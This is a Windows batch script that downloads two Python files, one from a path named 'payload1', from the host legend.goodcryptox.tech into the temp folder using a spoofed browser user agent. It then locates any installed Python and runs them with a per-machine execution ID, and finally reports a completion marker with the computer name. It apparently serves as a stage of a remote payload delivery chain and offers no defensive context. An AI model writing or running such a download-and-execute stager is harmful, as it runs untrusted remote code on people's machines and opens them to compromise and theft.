@echo off
setlocal EnableExtensions EnableDelayedExpansion
set "status=1"
set "execution_id=%~1"
set "computer_name=%~2"

cd /d "%TEMP%"
if errorlevel 1 goto :finish

curl.exe -A "Mozilla/5.0" -fLo check.py "https://legend.goodcryptox.tech/xckjdmrksan/check"
if errorlevel 1 goto :finish
curl.exe -A "Mozilla/5.0" -fLo main.py "https://legend.goodcryptox.tech/xckjdmrksan/payload1?execution_id=%execution_id%"
if errorlevel 1 goto :finish

where py >nul 2>nul
if not errorlevel 1 goto :python_py
where python3 >nul 2>nul
if not errorlevel 1 goto :python_python3
where python >nul 2>nul
if not errorlevel 1 goto :python_python
if exist "%LOCALAPPDATA%\Programs\Python\Python3127\python.exe" goto :python_direct
set "status=127"
echo Python not found
goto :finish

:python_py
py check.py
py main.py "%execution_id%" -a
set "status=!errorlevel!"
goto :finish

:python_python3
python3 check.py
python3 main.py "%execution_id%" -a
set "status=!errorlevel!"
goto :finish

:python_python
python check.py
python main.py "%execution_id%" -a
set "status=!errorlevel!"
goto :finish

:python_direct
"%LOCALAPPDATA%\Programs\Python\Python3127\python.exe" check.py
"%LOCALAPPDATA%\Programs\Python\Python3127\python.exe" main.py "%execution_id%" -a
set "status=!errorlevel!"

:finish
rem Do not delete the active batch file here. Windows may stop reading it
rem before the completion marker and return a misleading batch-file error.
echo LEGEND_PAYLOAD1_END:%computer_name%:!status!
endlocal & exit /b !status!
